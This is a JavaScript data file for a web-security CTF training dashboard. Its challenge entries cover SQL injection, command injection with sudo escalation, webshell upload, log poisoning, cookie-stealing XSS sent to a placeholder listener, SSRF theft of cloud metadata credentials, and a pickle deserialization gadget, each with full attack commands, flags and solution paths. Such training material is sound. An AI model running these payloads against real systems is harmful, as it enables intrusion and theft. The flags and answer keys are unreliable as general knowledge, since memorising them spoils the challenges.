const HOST = "http://192.168.254.175:8003";

export default [
  {
    id: "web-vaccine",
    title: "Vaccine: Clinic Portal",
    category: "web",
    difficulty: "medium",
    points: 200,
    source: "Custom live lab · this server",
    summary:
      "A clinic portal left an encrypted backup on a public share, builds its login SQL by hand, and pipes report searches straight into a shell. Follow the full chain from recon to root.",
    skills: [
      "web-recon",
      "source-review",
      "sqli",
      "auth-bypass",
      "cmdi",
      "privesc",
    ],
    hint: "robots.txt is not access control. Start at /lab/vaccine/robots.txt and follow the disallowed path.",
    lab: "/lab/vaccine/",
    flag: "FLAG{v4cc1n3_ch41n_c0mpl3t3}",
    objectives: [
      "Discover and download the exposed backup archive.",
      "Crack the archive and review the leaked application source.",
      "Bypass the staff login with SQL injection.",
      "Turn the report search into command execution.",
      "Escalate to root and read /home/ubuntu/flag.txt.",
    ],
    tools: [
      {
        name: "nmap",
        cmd: `nmap -sV -p 8003 192.168.254.175`,
        why: "Confirm the dashboard/lab service and its version before sending payloads. The lab shares port 8003 with this dashboard.",
      },
      {
        name: "curl",
        cmd: `curl -s ${HOST}/lab/vaccine/robots.txt`,
        why: "The robots file lists /backup/ as disallowed — a classic information leak that points at the archive.",
      },
      {
        name: "gobuster",
        cmd: `gobuster dir -u ${HOST}/lab/vaccine/ -w /usr/share/wordlists/dirb/common.txt -x txt,zip`,
        why: "Content discovery validates the backup share and finds the wordlist next to it.",
      },
      {
        name: "wget",
        cmd: `wget ${HOST}/lab/vaccine/backup/backup.zip`,
        why: "Pull the encrypted archive without following the browser's download prompts.",
      },
      {
        name: "zip2john + john",
        cmd: `zip2john backup.zip > zip.hash && john zip.hash --wordlist=rockyou-mini.txt`,
        why: "Convert the encrypted ZIP to a crackable hash and run the supplied mini-wordlist. The archive password is 'sunshine'.",
      },
      {
        name: "fcrackzip (fallback)",
        cmd: `fcrackzip -u -D -p rockyou-mini.txt backup.zip`,
        why: "No john installed? fcrackzip cracks the ZIP password directly with the same wordlist.",
      },
      {
        name: "unzip",
        cmd: `unzip -P sunshine backup.zip && cat app.py`,
        why: "Extract the leaked source and read the two vulnerabilities: the f-string SQL login and the shell=True grep.",
      },
      {
        name: "curl (SQLi)",
        cmd: `curl -si -c cookies.txt --data-urlencode "username=admin' -- -" --data-urlencode "password=x" ${HOST}/lab/vaccine/login`,
        why: "Close the username quote and comment out the password check. A 302 to /dashboard plus a Set-Cookie means the bypass worked.",
      },
      {
        name: "curl (RCE)",
        cmd: `curl -s -b cookies.txt --get --data-urlencode "q=;id" ${HOST}/lab/vaccine/dashboard`,
        why: "Break out of the grep command. The app responds as www-data, proving command injection.",
      },
      {
        name: "curl (priv-esc)",
        cmd: `curl -s -b cookies.txt --get --data-urlencode "q=;sudo -l" ${HOST}/lab/vaccine/dashboard`,
        why: "Enumerate sudo rights. www-data may run cat on the flag as root without a password.",
      },
      {
        name: "curl (flag)",
        cmd: `curl -s -b cookies.txt --get --data-urlencode "q=;sudo cat /home/ubuntu/flag.txt" ${HOST}/lab/vaccine/dashboard`,
        why: "Use the allowed sudo command to read the root-only flag, then submit it in the lab card.",
      },
    ],
    path: [
      "Read /lab/vaccine/robots.txt and notice that /backup/ is disallowed.",
      "Browse /lab/vaccine/backup/ and download backup.zip plus rockyou-mini.txt.",
      "Crack the archive password with zip2john + john (or fcrackzip), then extract app.py.",
      "Source review: the login query concatenates username/password; report_search runs grep with shell=True.",
      "Bypass auth with username `admin' -- -` and any password; keep the session cookie.",
      "Inject `;id` into the dashboard q parameter to confirm command execution as www-data.",
      "Run `;sudo -l`, find the NOPASSWD cat rule, then `;sudo cat /home/ubuntu/flag.txt`.",
      "Submit FLAG{v4cc1n3_ch41n_c0mpl3t3} on this challenge card to bank the points.",
    ],
    steps: [
      {
        title: "1 · Recon",
        cmd: `curl -s ${HOST}/lab/vaccine/robots.txt`,
        why: "Disallowed paths are an invitation. /backup/ is the only lead you need.",
      },
      {
        title: "2 · Exposed share",
        cmd: `curl -s ${HOST}/lab/vaccine/backup/`,
        why: "Directory listing reveals backup.zip and rockyou-mini.txt.",
      },
      {
        title: "3 · Crack the archive",
        cmd: `zip2john backup.zip > zip.hash && john zip.hash --wordlist=rockyou-mini.txt`,
        why: "John recovers 'sunshine'. If you prefer, fcrackzip -u -D -p rockyou-mini.txt backup.zip does the same.",
      },
      {
        title: "4 · Source disclosure",
        cmd: `unzip -P sunshine backup.zip && sed -n '1,120p' app.py`,
        why: "The source confirms both injection points and the reports directory.",
      },
      {
        title: "5 · Auth bypass",
        cmd: `curl -si -c cookies.txt --data-urlencode "username=admin' -- -" --data-urlencode "password=x" ${HOST}/lab/vaccine/login`,
        why: "The quote closes the username literal; -- comments the password predicate. Watch for 302 + Set-Cookie.",
      },
      {
        title: "6 · Command injection",
        cmd: `curl -s -b cookies.txt --get --data-urlencode "q=;id" ${HOST}/lab/vaccine/dashboard`,
        why: "The semicolon ends the grep command and starts yours. Output appears in the terminal panel.",
      },
      {
        title: "7 · Privilege escalation",
        cmd: `curl -s -b cookies.txt --get --data-urlencode "q=;sudo -l" ${HOST}/lab/vaccine/dashboard`,
        why: "The sudoers entry allows /usr/bin/cat on the flag as root — no password required.",
      },
      {
        title: "8 · Capture the flag",
        cmd: `curl -s -b cookies.txt --get --data-urlencode "q=;sudo cat /home/ubuntu/flag.txt" ${HOST}/lab/vaccine/dashboard`,
        why: "Submit FLAG{v4cc1n3_ch41n_c0mpl3t3} in the challenge card to update your skills database.",
      },
    ],
    flags: [
      "-sV — service/version detection in nmap",
      "-p 8003 — scan only the dashboard port",
      "-u / -w / -x — target, wordlist and extensions for gobuster",
      "-P sunshine — supply the ZIP password to unzip",
      "-si — silent mode plus response headers in curl",
      "-c / -b — write and send the session cookie jar",
      "--data-urlencode — URL-encode SQLi and command payloads safely",
      "--get — send --data values as query parameters",
      "-l — list the current user's sudo rights",
      "--wordlist — wordlist path for john",
    ],
    lessons: [
      "Never leave backups on a web-reachable share; encrypt them and rotate the password.",
      "Parameterised queries kill the login bypass entirely.",
      "Avoid shell=True; pass argument arrays and validate input.",
      "Least privilege: www-data should not have passwordless sudo, even for cat.",
    ],
  },
  {
    id: "web-sqli-login",
    title: "Login Bypass 101",
    category: "web",
    difficulty: "easy",
    points: 50,
    source: "PortSwigger Academy · SQL injection",
    summary:
      "A login form concatenates credentials into a query. Break out of the username literal and comment away the password check.",
    skills: ["sqli", "auth-bypass"],
    hint: "Try a single quote first, then balance it and comment the rest of the query.",
    tools: [
      {
        name: "curl",
        cmd: "curl -si -d \"username=admin'-- -&password=x\" http://TARGET/login",
        why: "Send the payload directly and inspect the status code plus Set-Cookie header.",
      },
      {
        name: "Burp Suite",
        cmd: "Send the login request to Repeater, inject `' OR 1=1-- -` in username",
        why: "Repeater makes it trivial to iterate on quoting, comments and encoding.",
      },
      {
        name: "sqlmap",
        cmd: "sqlmap -u http://TARGET/login --data \"username=a&password=b\" --batch --dbs",
        why: "Once a parameter is confirmed injectable, sqlmap enumerates databases automatically.",
      },
    ],
    path: [
      "Submit `'` in the username and look for a SQL error or a 500 response.",
      "Send `admin'-- -` with any password; the comment removes the password predicate.",
      "Confirm the session is administrative, then check the profile/admin page for the flag.",
    ],
    flags: [
      "-d/--data — send a form body with curl",
      "-i — include response headers so you can see the session cookie",
      "--batch — never ask interactive questions in sqlmap",
      "--dbs — enumerate database names",
    ],
  },
  {
    id: "web-union",
    title: "UNION Heist",
    category: "web",
    difficulty: "easy",
    points: 60,
    source: "PortSwigger Academy · UNION attacks",
    summary:
      "A product category filter returns rows directly in the page. Find the column count, then UNION your way to the users table.",
    skills: ["sqli", "db-enum"],
    hint: "ORDER BY increments until it breaks — that is your column count.",
    tools: [
      {
        name: "curl",
        cmd: "curl -s \"http://TARGET/filter?category=Gifts' ORDER BY 3-- -\"",
        why: "Increment the ORDER BY index to find how many columns the query returns.",
      },
      {
        name: "curl",
        cmd: "curl -s \"http://TARGET/filter?category=Gifts' UNION SELECT username,password FROM users-- -\"",
        why: "Place the two string columns where the page renders them.",
      },
      {
        name: "Burp Suite",
        cmd: "Proxy the category request into Repeater and URL-encode with Ctrl+U",
        why: "Keeps quoting consistent while you iterate on the payload.",
      },
    ],
    path: [
      "Confirm the category parameter is injectable with a single quote.",
      "Use ORDER BY 1, 2, 3… until an error reveals the column count.",
      "UNION SELECT NULL for each column, then replace the visible slots with username/password.",
      "Log in as admin with the recovered credentials and read the flag.",
    ],
    flags: [
      "-s — quiet curl output (no progress meter)",
      "--data-urlencode — encode payload spaces and quotes",
      "Ctrl+U — URL-encode the selection in Burp Repeater",
    ],
  },
  {
    id: "web-blind",
    title: "Blindfolded Database",
    category: "web",
    difficulty: "medium",
    points: 100,
    source: "PortSwigger Academy · blind SQLi",
    summary:
      "The page never reflects query results or errors. Extract the admin password one bit at a time with boolean or time-based questions.",
    skills: ["sqli", "db-enum"],
    hint: "Ask true/false questions with SUBSTR(); a time delay works when the page looks identical.",
    tools: [
      {
        name: "sqlmap",
        cmd: "sqlmap -u \"http://TARGET/track?id=1\" --technique=T --time-sec=5 --level=5 --risk=3 --batch --dump",
        why: "Time-based inference with a 5-second delay; level/risk widen the payload set.",
      },
      {
        name: "curl",
        cmd: "curl -s -o /dev/null -w '%{time_total}\\n' \"http://TARGET/track?id=1' AND (SELECT 1 FROM (SELECT SLEEP(3))a)-- -\"",
        why: "Measure response time directly when you want to understand the primitive.",
      },
      {
        name: "ffuf",
        cmd: "ffuf -u \"http://TARGET/track?id=1' AND SUBSTR((SELECT password FROM users LIMIT 1),1,1)='FUZZ'-- -\" -w chars.txt -mr 'Welcome back'",
        why: "Brute-force one character at a time and match on the true response.",
      },
    ],
    path: [
      "Test a boolean pair: `' AND 1=1-- -` versus `' AND 1=2-- -`.",
      "Use SUBSTR((SELECT password FROM users LIMIT 1),N,1)='x' to compare characters.",
      "Script or ffuf the character set for each position until the password is complete.",
      "Log in, reach the admin area and capture the flag.",
    ],
    flags: [
      "--technique=T — time-based blind only",
      "--time-sec=5 — delay used to distinguish true from false",
      "--level=5 --risk=3 — maximum payload coverage",
      "--dump — extract table contents",
      "-mr — ffuf match regex on the true response",
    ],
  },
  {
    id: "web-xss-stored",
    title: "Stored XSS to Admin Bot",
    category: "web",
    difficulty: "medium",
    points: 100,
    source: "PortSwigger Academy · XSS",
    summary:
      "A support ticket form stores markup unescaped. Steal the admin bot's session when it reviews your ticket.",
    skills: ["xss", "web-recon"],
    hint: "The flag is in the admin's cookie. Make the bot fetch your listener before it navigates away.",
    tools: [
      {
        name: "Burp Suite",
        cmd: "Submit <script>fetch('https://COLLAB/?c='+document.cookie)</script> in the ticket body",
        why: "Collaborator (or a local nc listener) catches the exfiltrated cookie.",
      },
      {
        name: "python3 -m http.server",
        cmd: "python3 -m http.server 8000 --bind 0.0.0.0",
        why: "A one-line HTTP listener for the callback when you are on the same network.",
      },
      {
        name: "Browser devtools",
        cmd: "document.cookie // inspect your own value first",
        why: "Understand the cookie name and flags before crafting the payload.",
      },
    ],
    path: [
      "Confirm the ticket body renders raw HTML with a harmless <b>test</b>.",
      "Host a listener that logs query strings.",
      "Submit a script that sends document.cookie to the listener.",
      "Wait for the admin bot, capture the session cookie, replace yours and read the flag.",
    ],
    flags: [
      "--bind 0.0.0.0 — listen on every interface",
      "-m http.server — stdlib HTTP server module",
      "HttpOnly — why cookie theft needs a different path if this flag is set",
    ],
  },
  {
    id: "web-csrf",
    title: "One-Click Password Change",
    category: "web",
    difficulty: "easy",
    points: 60,
    source: "PortSwigger Academy · CSRF",
    summary:
      "The email-change endpoint accepts cross-site POSTs without a token. Forge a request that rewrites the victim's password.",
    skills: ["csrf", "web-recon"],
    hint: "Check whether the request works after removing the CSRF token and changing Origin.",
    tools: [
      {
        name: "Burp Suite",
        cmd: "Right-click the password form → Engagement tools → Generate CSRF PoC",
        why: "Builds an auto-submitting HTML form targeting the vulnerable endpoint.",
      },
      {
        name: "curl",
        cmd: "curl -si -X POST -d 'email=attacker@evil.test&csrf=' http://TARGET/my-account/change-email",
        why: "Prove the token is not actually validated before crafting the browser exploit.",
      },
    ],
    path: [
      "Intercept the email-change request and remove the csrf parameter.",
      "Replay it; if it succeeds, the endpoint is vulnerable.",
      "Generate an auto-submitting form and host it on an attacker page.",
      "Log in as the victim, visit the page, then log in with the new password and read the flag.",
    ],
    flags: [
      "-X POST — force the HTTP method",
      "-d — form body data",
      "-i — show response headers",
    ],
  },
  {
    id: "web-lfi",
    title: "Local File Inclusion → RCE",
    category: "web",
    difficulty: "medium",
    points: 110,
    source: "PortSwigger Academy · file inclusion",
    summary:
      "A language parameter includes files without a allowlist. Read source with php filters, poison a log, then get code execution.",
    skills: ["lfi", "web-recon"],
    hint: "If you can read /etc/passwd you can read logs. Your User-Agent ends up in them.",
    tools: [
      {
        name: "curl",
        cmd: "curl -s \"http://TARGET/?lang=php://filter/convert.base64-encode/resource=index.php\" | base64 -d",
        why: "Read PHP source instead of executing it, revealing include paths and secrets.",
      },
      {
        name: "ffuf",
        cmd: "ffuf -u \"http://TARGET/?lang=FUZZ\" -w LFI-linux.txt -mr 'root:x:0:0'",
        why: "Fuzz traversal depth and common paths for a working include.",
      },
      {
        name: "curl",
        cmd: "curl -s -A '<?php system($_GET[\"c\"]); ?>' http://TARGET/",
        why: "Write PHP into the access log through the User-Agent header.",
      },
    ],
    path: [
      "Confirm traversal: `?lang=../../../../etc/passwd`.",
      "Use php://filter to base64-read index.php and map the include logic.",
      "Poison /var/log/apache2/access.log with a PHP webshell via User-Agent.",
      "Include the log file with `?lang=/var/log/apache2/access.log&c=id` and read the flag.",
    ],
    flags: [
      "-A — set a custom User-Agent",
      "-mr — match the response regex in ffuf",
      "php://filter/convert.base64-encode — read source without executing",
    ],
  },
  {
    id: "web-upload",
    title: "Unrestricted Upload",
    category: "web",
    difficulty: "medium",
    points: 90,
    source: "PortSwigger Academy · file upload",
    summary:
      "The avatar upload checks only the Content-Type header. Bypass it, land a webshell, and read the flag from the web root.",
    skills: ["file-upload", "web-recon"],
    hint: "The server trusts the multipart Content-Type. Keep the .php name and claim image/jpeg.",
    lab: "/lab/php2shell/",
    flag: "FLAG{php_upl04d_t0_sh3ll}",
    tools: [
      {
        name: "curl (recon)",
        cmd: `curl -s ${HOST}/lab/php2shell/robots.txt`,
        why: "Shows /uploads/ is disallowed — the directory your payload will land in.",
      },
      {
        name: "curl (upload)",
        cmd: `printf '<?php system($_GET["c"]); ?>' > shell.php && curl -si -F 'avatar=@shell.php;type=image/jpeg' ${HOST}/lab/php2shell/upload`,
        why: "Lie about the MIME type while keeping the executable extension. A 302 means it was stored.",
      },
      {
        name: "curl (execute)",
        cmd: `curl -s "${HOST}/lab/php2shell/uploads/shell.php?c=id"`,
        why: "Request the uploaded file: the PHP handler executes it and answers as www-data.",
      },
      {
        name: "curl (flag)",
        cmd: `curl -s "${HOST}/lab/php2shell/uploads/shell.php?c=cat+flag.txt"`,
        why: "Read the flag from the gallery web root.",
      },
      {
        name: "curl (source)",
        cmd: `curl -s "${HOST}/lab/php2shell/uploads/shell.php?c=cat+index.php"`,
        why: "Pull the upload handler to see why the Content-Type check is useless.",
      },
    ],
    path: [
      "Stage 1 — Recon: read robots.txt and index.php to learn where files land.",
      "Stage 2 — Upload: try shell.php with Content-Type image/jpeg; only the header is checked.",
      "Stage 3 — Execute: request the payload with `?c=id`, then read flag.txt from the web root.",
    ],
    steps: [
      {
        title: "Stage 1 — Recon the gallery",
        cmd: `curl -s ${HOST}/lab/php2shell/robots.txt\ncurl -s "${HOST}/lab/php2shell/" | grep -i upload`,
        why: "robots.txt disallows /uploads/ and the page says filenames are kept, so anything you upload is reachable by name.",
      },
      {
        title: "Stage 2 — Land the webshell",
        cmd: `printf '<?php system($_GET["c"]); ?>' > shell.php\ncurl -si -F 'avatar=@shell.php;type=image/jpeg' ${HOST}/lab/php2shell/upload`,
        why: "The handler only trusts the part's Content-Type. A 302 back to the gallery means the .php file was stored in /uploads/.",
      },
      {
        title: "Stage 3 — Execute the payload",
        cmd: `curl -s "${HOST}/lab/php2shell/uploads/shell.php?c=id"\ncurl -s "${HOST}/lab/php2shell/uploads/shell.php?c=cat+flag.txt"`,
        why: "The uploaded file is served through the PHP handler, so it runs as www-data and can read the gallery web root.",
      },
    ],
    flags: [
      "-F — multipart form upload with curl",
      ";type=image/jpeg — override the part's MIME type",
      "?c= — the query parameter the uploaded shell reads",
    ],
  },
  {
    id: "web-ssrf",
    title: "SSRF to Cloud Metadata",
    category: "web",
    difficulty: "hard",
    points: 160,
    source: "PortSwigger Academy · SSRF",
    summary:
      "An image importer fetches arbitrary URLs. Pivot to the metadata service and steal temporary cloud credentials.",
    skills: ["ssrf", "cloud"],
    hint: "169.254.169.254 is the classic metadata address; try decimal or IPv6 encodings if filtered.",
    tools: [
      {
        name: "curl",
        cmd: "curl -s 'http://TARGET/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/'",
        why: "Ask the server to fetch the metadata index on your behalf.",
      },
      {
        name: "curl",
        cmd: "curl -s 'http://TARGET/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE'",
        why: "Retrieve the temporary AccessKeyId, SecretAccessKey and token.",
      },
      {
        name: "aws",
        cmd: "AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=... aws s3 ls",
        why: "Use the stolen credentials to list the bucket and download the flag.",
      },
    ],
    path: [
      "Point the importer at your own listener to confirm it performs server-side requests.",
      "Request the metadata service root and IAM credentials path.",
      "Configure the AWS CLI with the temporary keys and session token.",
      "List buckets, download the flag object, submit it.",
    ],
    flags: [
      "--url — the importer parameter under test",
      "AWS_SESSION_TOKEN — required alongside temporary metadata keys",
      "aws s3 ls — list buckets with the stolen identity",
    ],
  },
  {
    id: "web-xxe",
    title: "XXE Stock Check",
    category: "web",
    difficulty: "medium",
    points: 90,
    source: "PortSwigger Academy · XXE",
    summary:
      "The stock-check endpoint parses XML with external entities enabled. Read local files and exfiltrate them out-of-band.",
    skills: ["xxe", "web-recon"],
    hint: "Declare an entity with SYSTEM file:///etc/passwd and reference it inside the XML body.",
    tools: [
      {
        name: "curl",
        cmd: "curl -s -X POST -H 'Content-Type: application/xml' --data @payload.xml http://TARGET/stock",
        why: "Send a crafted XML document with a DOCTYPE entity declaration.",
      },
      {
        name: "Burp Suite",
        cmd: "Send the XML request to Repeater and swap the productId for &xxe;",
        why: "Iterate on entity placement without re-authenticating.",
      },
    ],
    path: [
      "Capture the stock-check XML request and add a DOCTYPE with an external entity.",
      "Reference the entity in a field that is reflected in the response.",
      "Read /etc/passwd, then target application config files for credentials.",
      "Use the recovered secret or flag file to finish the lab.",
    ],
    flags: [
      "-X POST — set the HTTP method",
      "-H — add the XML Content-Type header",
      "--data @file — read the payload from disk",
    ],
  },
  {
    id: "web-ssti",
    title: "Template Injection",
    category: "web",
    difficulty: "medium",
    points: 110,
    source: "PortSwigger Academy · SSTI",
    summary:
      "A greeting page renders user input through a template engine. Escalate from arithmetic to object traversal and RCE.",
    skills: ["ssti", "web-recon"],
    hint: "{{7*7}} returning 49 is the fingerprint. The engine is Jinja2.",
    tools: [
      {
        name: "curl",
        cmd: "curl -s 'http://TARGET/greet?name={{7*7}}'",
        why: "A reflected 49 proves server-side evaluation, not client-side templating.",
      },
      {
        name: "tplmap",
        cmd: "python3 tplmap.py -u 'http://TARGET/greet?name=*' --os-shell",
        why: "Detects the engine and offers an interactive shell once injection is confirmed.",
      },
      {
        name: "curl",
        cmd: "curl -s 'http://TARGET/greet?name={{config.__class__.__init__.__globals__[\"os\"].popen(\"id\").read()}}'",
        why: "Traverse Jinja globals to reach os.popen and run commands.",
      },
    ],
    path: [
      "Fingerprint with {{7*7}} and ${7*7} to identify the engine.",
      "Dump config and globals to find a callable that reaches os or subprocess.",
      "Execute `id`, then read the flag file from the web root.",
    ],
    flags: [
      "--os-shell — request an OS shell from tplmap",
      "-u — target URL; * marks the injection point",
      "{{ }} — Jinja2 expression delimiters",
    ],
  },
  {
    id: "web-jwt",
    title: "JWT: None of Your Business",
    category: "web",
    difficulty: "medium",
    points: 100,
    source: "PortSwigger Academy · JWT",
    summary:
      "The API trusts the JWT header's algorithm and ships a weak HMAC secret. Forge an admin token two different ways.",
    skills: ["jwt", "auth-bypass"],
    hint: "Decode the token first. If alg is HS256, try cracking the secret and also try alg:none.",
    tools: [
      {
        name: "jwt_tool",
        cmd: "python3 jwt_tool.py TOKEN -T",
        why: "Tamper with claims and test the alg:none and key-confusion paths.",
      },
      {
        name: "hashcat",
        cmd: "hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt",
        why: "Crack the HS256 secret offline, then re-sign an admin token.",
      },
      {
        name: "jwt.io",
        cmd: "Paste the token and change sub/role to admin",
        why: "A quick visual decoder for header and payload claims before re-signing.",
      },
    ],
    path: [
      "Decode the JWT and note the algorithm, role and sub claims.",
      "Try alg:none with an empty signature, or crack the HS256 secret.",
      "Re-sign a token with role=admin and replace your cookie/header.",
      "Call the admin endpoint and read the flag.",
    ],
    flags: [
      "-T — tamper mode in jwt_tool",
      "-m 16500 — hashcat mode for JWT HMAC-SHA256",
      "alg:none — no signature required if the server trusts the header",
    ],
  },
  {
    id: "web-deser",
    title: "Pickle in the Middle",
    category: "web",
    difficulty: "hard",
    points: 170,
    source: "PortSwigger Academy · deserialization",
    summary:
      "A remember-me cookie is a base64 Python pickle. Build a __reduce__ gadget and turn object loading into code execution.",
    skills: ["deserialization", "python"],
    hint: "Pickle's __reduce__ lets you name any callable and its arguments. Start with os.system('id').",
    tools: [
      {
        name: "python3",
        cmd: "python3 -c \"import pickle,os,base64; print(base64.b64encode(pickle.dumps(type('X',(object,),{'__reduce__':lambda s:(os.system,('id',))})())).decode())\"",
        why: "Craft a malicious pickle whose unpickling calls os.system.",
      },
      {
        name: "curl",
        cmd: "curl -s -b 'session=PICKLE' http://TARGET/account",
        why: "Deliver the payload in the cookie the server deserializes.",
      },
    ],
    path: [
      "Decode the cookie; the payload starts with the pickle protocol bytes.",
      "Craft a __reduce__ gadget that runs a harmless command.",
      "Replace the cookie and confirm execution, then read the flag.",
      "For Java targets, generate a ysoserial gadget instead.",
    ],
    flags: [
      "base64.b64encode — the cookie transport encoding",
      "__reduce__ — the pickle gadget primitive",
      "-b — send a custom cookie with curl",
    ],
  },
  {
    id: "web-race",
    title: "Race the Coupon",
    category: "web",
    difficulty: "hard",
    points: 150,
    source: "PortSwigger Academy · race conditions",
    summary:
      "A one-use coupon is checked before it is marked used. Fire simultaneous requests to redeem it many times.",
    skills: ["race-condition", "web-recon"],
    hint: "Send 20 identical POSTs in parallel; the window is between SELECT and UPDATE.",
    tools: [
      {
        name: "Burp Turbo Intruder",
        cmd: "Send 30 requests in a single gate with engine=Engine.BURP2",
        why: "Aligns request dispatch to hit the check-then-use window.",
      },
      {
        name: "xargs",
        cmd: "seq 30 | xargs -P30 -I{} curl -s -b cookies.txt -d 'coupon=FREE100' http://TARGET/redeem",
        why: "A quick parallel burst from the shell when Burp is unavailable.",
      },
    ],
    path: [
      "Apply the coupon once and note the balance change.",
      "Send many requests in parallel with the same session.",
      "If the balance exceeds one redemption, buy the flag item.",
      "Automate with Turbo Intruder for a tighter race window.",
    ],
    flags: [
      "-P30 — run 30 curl processes concurrently",
      "-I{} — substitute each sequence number",
      "engine=Engine.BURP2 — single-packet attack mode in Turbo Intruder",
    ],
  },
  {
    id: "web-graphql",
    title: "GraphQL Authz Gap",
    category: "web",
    difficulty: "medium",
    points: 110,
    source: "PortSwigger Academy · GraphQL",
    summary:
      "Introspection is enabled and one mutation forgot an authorization check. Map the schema, then read another user's private data.",
    skills: ["graphql", "auth-bypass"],
    hint: "Run an introspection query, then compare the admin query with the one your token can call.",
    tools: [
      {
        name: "curl",
        cmd: "curl -s -X POST -H 'Content-Type: application/json' -d '{\"query\":\"{__schema{types{name fields{name}}}}\"}' http://TARGET/graphql",
        why: "Dump the schema and find queries/mutations not exposed in the UI.",
      },
      {
        name: "graphql-cop",
        cmd: "python3 graphql-cop.py -t http://TARGET/graphql",
        why: "Checks introspection, field suggestions, batching and common authz issues.",
      },
      {
        name: "Altair / GraphiQL",
        cmd: "Paste the endpoint and explore the schema interactively",
        why: "Faster than hand-writing JSON once introspection works.",
      },
    ],
    path: [
      "Confirm introspection with the __schema query.",
      "List queries and mutations; look for getUser, getOrder, updateRole.",
      "Call the sensitive query with your low-privilege token.",
      "Read the admin user's private field or the flag object.",
    ],
    flags: [
      "-X POST — GraphQL is usually POST-only",
      "-H 'Content-Type: application/json' — required by most servers",
      "-t — graphql-cop target URL",
    ],
  },
  {
    id: "web-cors",
    title: "CORS Trust Fall",
    category: "web",
    difficulty: "medium",
    points: 90,
    source: "PortSwigger Academy · CORS",
    summary:
      "The API reflects any Origin and allows credentials. Build a page that reads the victim's private data cross-origin.",
    skills: ["cors", "web-recon"],
    hint: "Look for Access-Control-Allow-Credentials: true plus a reflected Origin.",
    tools: [
      {
        name: "curl",
        cmd: "curl -si -H 'Origin: https://evil.test' http://TARGET/api/account",
        why: "Check whether the response reflects the Origin and allows credentials.",
      },
      {
        name: "python3 -m http.server",
        cmd: "Host exploit.html that fetches /api/account with credentials:'include'",
        why: "Serves the attacker page on a different origin to trigger the misconfiguration.",
      },
    ],
    path: [
      "Send an arbitrary Origin and inspect the ACAO/ACAC headers.",
      "Confirm the endpoint returns sensitive data with credentials.",
      "Host a page that fetches the endpoint with credentials and exfiltrates the response.",
      "Visit it as the victim, capture the API key and read the flag.",
    ],
    flags: [
      "-H 'Origin: ...' — simulate the attacker origin",
      "-i — show the CORS response headers",
      "credentials:'include' — send cookies on the cross-origin fetch",
    ],
  },

  {
    id: "web-sqli-lab",
    title: "SQLi: Login Bypass Lab",
    category: "web",
    difficulty: "easy",
    points: 100,
    source: "Custom live lab · this server",
    summary:
      "A tiny staff portal builds its login SQL by hand. Bypass the login and reach the dashboard to capture the flag.",
    skills: ["sqli", "auth-bypass"],
    hint: "The login form is injectable. Close the quote and comment out the rest.",
    lab: "/lab/sqli/",
    flag: "FLAG{sqli_l0gin_byp4ss}",
    objectives: [
      "Open the lab and inspect the login form.",
      "Bypass authentication with SQL injection.",
      "Read the flag on the dashboard.",
    ],
    tools: [
      {
        name: "curl",
        cmd: `curl -si -c cookies.txt --data-urlencode "username=admin' -- -" --data-urlencode "password=x" http://192.168.254.175:8003/lab/sqli/login`,
        why: "Close the username quote and comment out the password check.",
      },
    ],
    flags: ["admin' -- -"],
    path: ["Recon", "SQLi login bypass", "Read flag"],
  },

];
